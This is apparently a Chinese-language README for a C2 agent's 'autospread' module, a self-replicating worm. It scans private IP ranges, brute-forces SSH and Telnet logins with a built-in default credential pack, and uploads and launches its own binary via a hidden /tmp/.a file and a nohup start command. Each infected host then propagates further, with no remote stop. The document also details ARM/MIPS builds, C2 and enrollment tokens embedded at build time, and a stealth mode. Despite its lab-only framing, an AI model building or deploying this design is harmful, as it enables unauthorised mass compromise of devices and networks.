# AUTOSPREAD — Agent 本地自主传播（隔离实验室）

`internal/autospread` 让 Agent 在启动后**不依赖 C2 指令、Worker 或操作者逐步下令**，在配置限定的 lab IP 范围内自行循环：TCP 探活 → 复用既有 SSH/Telnet 连接器尝试有限凭据 → 上传 artifact 与当前 autospread 配置 → 执行带 `-autospread-config` 的启动模板 → 记录目标状态 → 等待下一轮。每个被成功感染的子代都会加载同一份上传配置，成为新的本地传播节点，形成递归传播闭环。

该能力默认关闭。只有 cmd/agent 显式传入 `-autospread-config <path>`（或 `ATOMIC_AUTOSPREAD_CONFIG`）且 JSON 中 `enabled: true` 才会启动后台 goroutine。不传 flag、配置 disabled 或旧版 Agent 的行为不变。没有 dashboard 改动，也没有新增任何远程停止/重启/下发命令的入口。

> 仅用于一次性、快照可回滚、网络隔离的 lab VM。示例配置默认 `enabled: false`，只包含 RFC1918/loopback 示例范围，不内置公网目标。

## 1. 启动方式

```powershell
# 示例：先在本地副本中把 enabled 改为 true，并改成实际 lab 网段
Copy-Item configs\autospread.example.json configs\autospread.lab.json
.\artifacts\agent-autospread-linux-amd64 -autospread-config ./configs/autospread.lab.json -log-level info
```

或使用环境变量：

```powershell
$env:ATOMIC_AUTOSPREAD_CONFIG = "configs/autospread.lab.json"
.\artifacts\agent-autospread-linux-amd64 -log-level info
```

语义：

- 未设置配置路径：autospread 完全不启动，旧行为。
- 设置了路径但 JSON 非法、`allowed_cidrs` 为空/越界、artifact 缺失、读取失败等：Agent 在启动阶段报错并退出，**不拨号**。
- JSON 合法但 `enabled: false`：记录一条 disabled 日志，不启动循环。
- JSON 合法且 `enabled: true`：先完成配置校验、目标展开、artifact 读取、scope 构建，再启动 `go runner.Run(ctx)`；该 goroutine 与 Agent C2 主循环并行。
- C2 断线/不可达不影响循环；循环不访问 C2。Agent 进程退出、收到 SIGINT/SIGTERM 或父上下文取消才会让循环结束。没有远程 stop/kill 命令。若需进程级守护/重启，由 selfheal/进程守护另行负责。

## 2. 配置语义

示例见 [`configs/autospread.example.json`](configs/autospread.example.json)。JSON 采用严格解码，未知字段会报错。

| 字段 | 默认值 | 语义 |
|---|---|---|
| `enabled` | `false` | 是否启用本地自主传播；默认关闭。 |
| `allowed_cidrs` | 无，必填 | IPv4 CIDR 白名单，fail-closed。默认只允许完全落在 `10.0.0.0/8`、`172.16.0.0/12`、`192.168.0.0/16`、`127.0.0.0/8` 内的前缀；`172.0.0.0/8` 这类部分公网段也会拒绝。仅支持 IPv4（既有 propagation 限制）。 |
| `protected_ips` | 空 | 额外禁止访问的 IPv4。还会自动加入本机所有接口 IPv4，避免感染自身。 |
| `allow_non_private_cidrs` | `false` | 显式危险选项：允许非私网/回环 CIDR。仅用于有明确边界的实验网；示例不启用。即使开启也仍受 Scope、protected/self IP、展开上限约束。 |
| `ports` | `[22,23,2323]` | 扫描/尝试端口。2323 常见为 Telnet 备用端口。 |
| `protocols` | `["ssh","telnet"]` | 仅允许 `ssh`/`telnet`，复用现有 propagation connector。 |
| `interval_sec` | `60` | 两轮之间的基础间隔（秒），支持小数便于测试。 |
| `interval_jitter_percent` | `20` | 每轮等待在基础间隔上增加 `[0, base×pct%]` 的随机抖动；显式 `0` 关闭抖动。 |
| `scan_timeout_ms` | `800` | TCP 探活超时，仅用于连接开放端口，不重写协议。 |
| `start_timeout_ms` | `5000` | 上传后执行启动模板的命令超时。 |
| `target_timeout_sec` | `60` | 单目标整体预算（探活 + 凭据 + 上传 + 启动），也受轮次/进程上下文截止时间约束。 |
| `max_concurrency` | `4` | 每轮同时处理的目标上限（1–64）。 |
| `max_targets_per_round` | `64` | 每轮最多选择多少个**仍可尝试**的目标（1–4096）；成功目标与冷却中的目标先被跳过，再应用该上限。 |
| `retry_cooldown_sec` | `300` | 失败目标的初始冷却时间；之后按失败次数指数退避。 |
| `max_retry_cooldown_sec` | `3600` | 失败冷却上限。 |
| `credential_mode` | `"builtin"` | `builtin`（默认）：内置 credpack（SSH 16 + Telnet 26，保留 service/weight/vendor/tags）；若配置了 `credentials` 列表则追加到内置表之后。`explicit`：只使用 `credentials` 列表。`builtin+explicit`/`mixed` 为兼容别名，等同 `builtin`。 |
| `credentials` | 空 | 可选显式列表 `[{"username":"...","password":"..."}]`。无 Service 标记，作为通用凭据按协议过滤后用于 SSH/Telnet。**明文存在配置文件中，必须 0600、仅 lab、不要提交/打印**。日志/错误/状态绝不回显口令。 |
| `artifact` | 推荐 `"self"` | 特殊值 `"self"`（推荐，递归默认）：在 Linux 读取 `/proc/self/exe` 上传当前正在运行的 autospread Agent 自身，保证上传产物包含同样的递归传播代码与相同架构。也可写单个本地路径或 `{arch: path}` 映射；映射键匹配 `runtime.GOARCH`，可含 `"default"`。外部路径必须是**包含 autospread 的同源可执行产物**，不能使用不含 autospread 的 stressonly 产物，否则子代无法继续传播。 |
| `remote_path` | `/tmp/.a` | 远端 artifact 写入路径；同时派生配置路径 `<remote_path>.json`（默认 `/tmp/.a.json`）。两者都必须为简单绝对路径，仅允许字母数字 `/ . _ -`，拒绝 `..`、超长和 shell 元字符。artifact 上传权限 0700，配置上传权限 0600。 |
| `start_cmd` | 见下 | 单行 shell 模板，必须同时包含 `{{remote_path}}`、`{{remote_config}}` 与 `-autospread-config`；两个占位符分别替换为单引号转义的远端 artifact/config 路径。禁止换行/NUL，最大 2048 字节；缺失递归参数会配置报错，避免静默生成不会传播的子代。 |

默认启动模板：

```sh
chmod 0600 {{remote_config}}; chmod 0700 {{remote_path}}; nohup {{remote_path}} -autospread-config {{remote_config}} >/dev/null 2>&1 & echo $!
```

渲染后示例：

```sh
chmod 0600 '/tmp/.a.json'; chmod 0700 '/tmp/.a'; nohup '/tmp/.a' -autospread-config '/tmp/.a.json' >/dev/null 2>&1 & echo $!
```

上传流程：成功登录后先 `Upload(artifact, remote_path, 0700)`，再 `Upload(config, remote_config, 0600)`；两者都经现有 SSH/Telnet Executor 的 base64 上传路径。配置内容是当前 JSON 原文（经 `LoadConfig` 时逐字节保留；程序化构造的 Config 会序列化为等价规范化 JSON）。子代通过 `-autospread-config '/tmp/.a.json'` 读取同一白名单、端口、间隔、凭据策略；若含显式凭据，配置以 0600 明文落在目标上，仅限一次性隔离 lab，实验后随快照清除。

启动命令退出码 0 才记为 success；非 0/超时记为 failure 并进入冷却。它只证明启动命令返回成功，**不等于**子进程持续存活或 C2 上线确认；autospread 没有内置回连核实逻辑。

## 3. 目标展开与协议映射

1. `allowed_cidrs` 规范化去重并校验 lab 范围；`propagation.NewScope` 加入 `protected_ips` + 本机接口 IPv4。Scope 为空/不包含地址时 fail-closed。
2. 根据端口推断协议：
   - 已知端口：22/2222→ssh，23/2323/23231→telnet；若推断协议不在 `protocols` 中则跳过该端口。
   - 未知端口：仅当 `protocols` 恰有一个协议时继承该协议；配置了两个协议但端口含义不明时，配置校验直接报错，避免把 SSH/Telnet 乱配到错误端口。
3. `propagation.ExpandTargets` 展开 `allowed_cidrs × 端口`，最多 65536 个目标、跳过网络/广播地址、排除 Scope 外/受保护/本机地址。超过上限在启动阶段报错，不会先拨号。
4. 每目标键为 `address:port/protocol`，在内存中记录：`state`（`new`/`trying`/`cooldown`/`success`）、`tried`、`successes`、`failures`、`last_outcome`、`last_error`、`last_attempt`、`next_retry`。状态只在当前进程内存，重启后丢失。
5. 每轮先跳过 `success`、正在 `trying` 或 `cooldown` 未到期的目标，取前 `max_targets_per_round` 个可用目标，再由最多 `max_concurrency` 个 worker 并行处理。
6. 成功目标以后各轮都不再尝试；失败目标按 `retry_cooldown_sec × 2^(failures-1)`（有上限）进入冷却，到期后可重试。因此循环持续运行，但不会每轮重复打同一批失败目标。
7. 每次实际目标处理：Scope 再检查 → Telnet 大小预检 → TCP 探活 → `TryCredentialsWithPolicy` → `Upload(artifact,0700)` → `Upload(config,0600)` → `Run(start_cmd)` → 记录结果。连接器完全复用 `internal/propagation` 的 `SSHConnector`/`TelnetConnector`/`Engine`，未重写 SSH/Telnet 协议。

默认凭据尝试策略（内部固定，沿用安全护栏）：每目标最多 3 次、固定间隔 1000ms、指数退避 2000ms 起/30000ms 封顶、±20% 抖动、同一 Engine 全局 2 次/秒、锁定冷却 900 秒、未知错误立即停止。单目标超时/取消会中止未完成尝试。

## 4. Artifact、递归配置与架构（含 ARM 示例）

**递归推荐写法是 `"artifact": "self"`：**

```json
{
  "enabled": true,
  "allowed_cidrs": ["192.168.56.0/24"],
  "ports": [22, 23, 2323],
  "protocols": ["ssh", "telnet"],
  "credential_mode": "builtin",
  "artifact": "self",
  "remote_path": "/tmp/.a"
}
```

`"self"` 在 Linux 上直接读取 `/proc/self/exe` 的字节作为上传 artifact。当前二进制已经包含 `internal/autospread` 与 Agent 主循环，所以子目标拿到的是**同架构、同源、同样具备递归传播能力**的可执行文件；随后上传当前配置到 `/tmp/.a.json` 并以 `-autospread-config '/tmp/.a.json'` 启动，子代从自己的 `/proc/self/exe` 再上传自身与同一配置，形成自持闭环。`configs/autospread.example.json` 已改为 `"artifact": "self"`。

也兼容显式路径或架构映射：

```json
{
  "artifact": {
    "amd64": "artifacts/agent-autospread-linux-amd64",
    "arm64": "artifacts/agent-autospread-linux-arm64",
    "default": "artifacts/agent-autospread-linux-amd64"
  }
}
```

映射键匹配 `runtime.GOARCH`（`amd64`/`386`/`arm64`/`arm` 等），可含 `"default"`。相对路径按当前工作目录、配置目录、配置目录父目录依次解析；必须是 1..64 MiB 普通文件。**这些外部文件必须本身是用包含 autospread 的当前源码构建的同架构产物**；不要让映射指向不含 autospread 的 `agent-stressonly-*`、worker 或其他程序，否则子代只会运行该程序而不会继续传播。保守做法就是使用 `"self"`。

**ARM（GOARM=7）示例**：仓库已额外交叉编译包含 autospread 的 ARM Agent：`artifacts/agent-autospread-linux-arm-v7` 与 `artifacts/agent-autospread-linux-arm64`（内嵌同样受控的 bootstrapped 参数）。在配置中写：

```json
{
  "enabled": true,
  "allowed_cidrs": ["192.168.56.0/24"],
  "ports": [22, 23, 2323],
  "protocols": ["ssh", "telnet"],
  "credential_mode": "builtin",
  "artifact": "self",
  "remote_path": "/tmp/.a"
}
```

在 ARM 版 Agent 内 `"self"` 会读取该 ARM 进程自身，自然上传 ARM 产物；无需也不应让 ARM 配置映射到 amd64 文件。Go 的 `runtime.GOARCH` 对 32 位 ARM 统一为 `arm`，不区分 GOARM，因此若要显式映射文件，armv7 与 armv5 必须分别指定匹配的 autospread ARM 构建，`"self"` 则不受这个映射歧义影响。`agent-stressonly-*` 不含 autospread 代码，不再作为递归载荷推荐。

### Telnet 上传上限

既有 `TelnetExecutor.Upload` 上限为 **4 MiB**，`SSHExecutor.Upload` 上限为 **64 MiB**。当前完整 `agent-autospread-linux-amd64` 约 14 MB，**不能**通过 Telnet 上传自身；autospread 在拨号前就检测 `len(artifact) > 4 MiB && protocol == telnet`，该目标直接失败并进入冷却，不会产生无效连接或部分上传。因此默认 `"artifact":"self"` 的递归闭环在 **SSH 目标**上成立；若要覆盖 Telnet 目标，需另外构建小于 4 MiB、包含同样递归逻辑的 autospread 精简载荷，并同时保持配置/启动参数一致。SSH 目标可使用完整产物。

## 5. 安全边界与失败处理

- `allowed_cidrs` 为空、非法、不在私网/回环且未显式 `allow_non_private_cidrs: true`：拒绝启动、不拨号。
- `protected_ips` 或自动发现的本机接口 IP：不展开、不连接；`processTarget` 还在每次 I/O 前再次 `Scope.Check`。
- 目标仅来自显式 CIDR × 端口，不接受 C2/远程指令追加目标；没有远程停止命令。
- 凭据来源仅内置公开默认包 + 可选本地显式列表；不读取 C2 task、不做 C2 指令执行、不打印密码。
- 单目标失败不会终止循环；每轮失败只影响该目标状态/冷却。可达性与协议超时受 `scan_timeout_ms`、`target_timeout_sec`、`start_timeout_ms` 限制。
- `start_cmd` 执行失败、上传失败、凭据失败、探活失败都记录为 failure 并冷却；成功目标永不重复感染（仅在同一进程/同一目标键内存状态有效）。
- **递归传播风险：** 子代加载的是同一份配置（相同 `allowed_cidrs`、端口、凭据、间隔与并发上限），会从自己的视角继续扫描；它不知道父代及其他子代已经感染了谁，可能对已经感染节点再次尝试或重复上传/启动。当前只有每进程内存的 success/cooldown 去重，跨进程/跨重启重复无法完全避免，这是已接受的设计取舍。实验应缩小 CIDR、保持低并发与冷却，并预期出现重复尝试/日志；不要在共享生产网使用。
- 上传到目标的配置包含显式凭据（如配置了 `credentials`）时是明文文件，但上传权限为 0600，默认启动前再次 `chmod 0600`；artifact 为 0700。日志/错误/状态不打印配置正文或密码。
- 首个失败目标会耗尽本轮 worker 槽直到目标超时；`max_concurrency` 控制并行，`max_targets_per_round` 控制公平性。
- 没有内置 C2 在线确认、没有跨进程去重、没有远程回滚。实验后应恢复 clean snapshot；如需停止必须本地发信号/结束进程。
- 传播仍是高噪声、破坏性 lab 行为：不要指向真实办公网/公网；建议 Host-only/Internal Network、每机快照、完整授权。

## 6. 构建（Linux amd64 bootstrapped）

便携 Go 环境：

```powershell
$env:GOROOT = "Y:\do\.tools\go"
$env:GOPATH = "Y:\do\.tools\gopath"
$env:GOCACHE = "Y:\do\.tools\gocache"
$env:GOPROXY = "https://goproxy.cn,direct"
$env:GOTOOLCHAIN = "local"
$env:PATH = "$env:GOROOT\bin;$env:PATH"
```

仓库已有实际构建产物 `artifacts/agent-autospread-linux-amd64`（内嵌现有实验 enrollment.persist.*、C2 与 SPKI pin；token 不在此文档中展示，也不应打印/提交）。如需重编译，用现有脚本或等价的进程内注入，不要把 token 写进命令行历史/日志/工单：

本次实际构建（递归补丁后）：`14,090,400` 字节，SHA-256 `eb206612dae3fe55902208dcc6a4bad505b6b7947b4d46f7d9e35627881c672b`。

顺带交叉编译的可递归 autospread 产物（均未在真实硬件/VM 实跑，只验证编译与文件哈希；均内嵌受控 bootstrapped 参数，按敏感文件保护）：

| 产物 | 构建标签/ABI | 字节 | SHA-256 |
|---|---|---:|---|
| `artifacts/agent-autospread-linux-arm-v7` | full，GOARM=7 | 13,762,720 | `8aedf3e3f901ae3d0ebfcdeceaff6f50c4e556e8c7bda6b4ed686c417380296b` |
| `artifacts/agent-autospread-linux-arm64` | full，arm64 | 13,172,896 | `2decf1c8c734a7cb03a21001fb0e5db7980ce13fc2100de62b016e44f179893e` |
| `artifacts/agent-autospread-linux-mips` | `-tags atomiccore`，GOMIPS=softfloat | 9,502,911 | `631f37f735dd41f2f96293f334d3da28780da9ca7b4a8991e9705d4ed5b934bd` |
| `artifacts/agent-autospread-linux-mipsle` | `-tags atomiccore`，GOMIPS=softfloat | 9,502,911 | `1202050fb4f2106b87afdcdb03f0557319cdbb9a344c2b37cf363db76a487aae` |

说明：完整版 MIPS 构建因 `modernc.org/sqlite` 在该架构的构建约束失败，改用 `atomiccore` 标签后成功；MIPS 版为精简 core 功能集，但包含 autospread。ARM 版为 full。上述跨架构构建只证明可编译，未上机验证。

```powershell
# 下面是结构示意，<...> 必须由受控构建进程注入，切勿打印真实值
$ld = "-s -w -X main.defaultC2=<lab-c2:1995> -X main.defaultEnrollID=<enr_...> -X main.defaultEnrollToken=<secret> -X main.defaultPin=<64-hex-spki-pin>"
$env:GOOS="linux"; $env:GOARCH="amd64"; $env:CGO_ENABLED="0"
go build -trimpath -ldflags $ld -o artifacts\agent-autospread-linux-amd64 .\cmd\agent
```

或使用 `scripts/build-bootstrapped-agent.ps1 -C2 ... -EnrollID ... -EnrollToken ... -Pin ... -GOOS linux -GOARCH amd64 -Out artifacts\agent-autospread-linux-amd64`，参数由受控进程/安全变量传入。产物二进制内嵌 enrollment token 属于敏感文件，权限建议 700，不要上传到共享 artifact store 或贴到聊天。

## 7. 测试与验证

```powershell
gofmt -w (Get-ChildItem internal\autospread\*.go).FullName cmd\agent\main.go
go test ./internal/autospread/... ./internal/propagation/... ./cmd/agent ./internal/agent -count=1
go vet ./internal/autospread/... ./internal/propagation/... ./cmd/agent ./internal/agent
```

`internal/autospread` 测试全部在本机 loopback mock 上运行，不访问真实设备：

- mock SSH server：真实 SSH 握手/密码认证/exec/stdin 上传；断言远端同时收到 artifact 与 `<remote_path>.json`、字节与本地所选 artifact/配置完全一致、upload 权限分别 0700/0600、启动命令包含 `-autospread-config '/tmp/.a.json'`。
- mock Telnet server：IAC 协商、login/password prompt、base64 双文件上传、marker 退出码；同样断言两文件内容/权限与递归启动参数。
- **递归闭环模拟：** 测试从远端 `start_cmd` 提取 `nohup '<artifact>' -autospread-config '<config>'` 两个参数，读取远端收到的 config，解析并确认 `enabled=true`、allowed CIDRs/显式凭据/remote_path/start_cmd 等保留；专用 `artifact:"self"` 测试使用可注入的当前 exe 路径，断言上传的是 self 字节、配置与本地原文逐字节相同，子代参数/配置可重新加载。
- 目标展开/端口协议映射、受保护 IP/本机 IP 排除、直接越界目标零连接、默认私网限制与显式覆盖。
- SSH 两目标 `max_targets_per_round=1` 多轮：第一轮只打 A、第二轮跳过 A 打 B、第三轮全部跳过；accepts 不增长。
- 失败冷却：失败后状态 `cooldown`、错误/失败计数/next_retry；未到期不拨号，到期重试指数退避。
- 并发：4 个 150ms 延迟 mock SSH，`max_concurrency=2`，峰值认证并发=2 且全部成功。
- 超时/取消：静默 TCP 服务导致目标超时并记录失败；已取消上下文零拨号；in-flight 取消快速返回。
- Telnet >4MiB 预检：失败且无新连接；小 artifact 成功上传启动。

限制：测试仅验证 mock 协议行为与本地编排，不证明真实设备兼容、shell 提示符/厂商 CLI 差异、权限、持久化或 C2 复核；真实环境必须使用隔离 VM 快照。

## 8. 关键文件

- [`internal/autospread/config.go`](internal/autospread/config.go)：JSON schema、严格解码、范围/路径/模板校验、`artifact:"self"`、原始配置字节保留、递归配置路径与启动模板校验。
- [`internal/autospread/runner.go`](internal/autospread/runner.go)：目标展开、探活、凭据复用、双文件上传（artifact+config）、带 `-autospread-config` 的启动、并发/冷却/循环、内存状态。
- [`internal/autospread/config_test.go`](internal/autospread/config_test.go)、[`runner_test.go`](internal/autospread/runner_test.go)、[`mock_servers_test.go`](internal/autospread/mock_servers_test.go)。
- [`cmd/agent/main.go`](cmd/agent/main.go)：`-autospread-config` flag、校验/启动 goroutine；stealth 模式下也 clone 该字符串避免 argv 擦除影响。
- [`configs/autospread.example.json`](configs/autospread.example.json)。
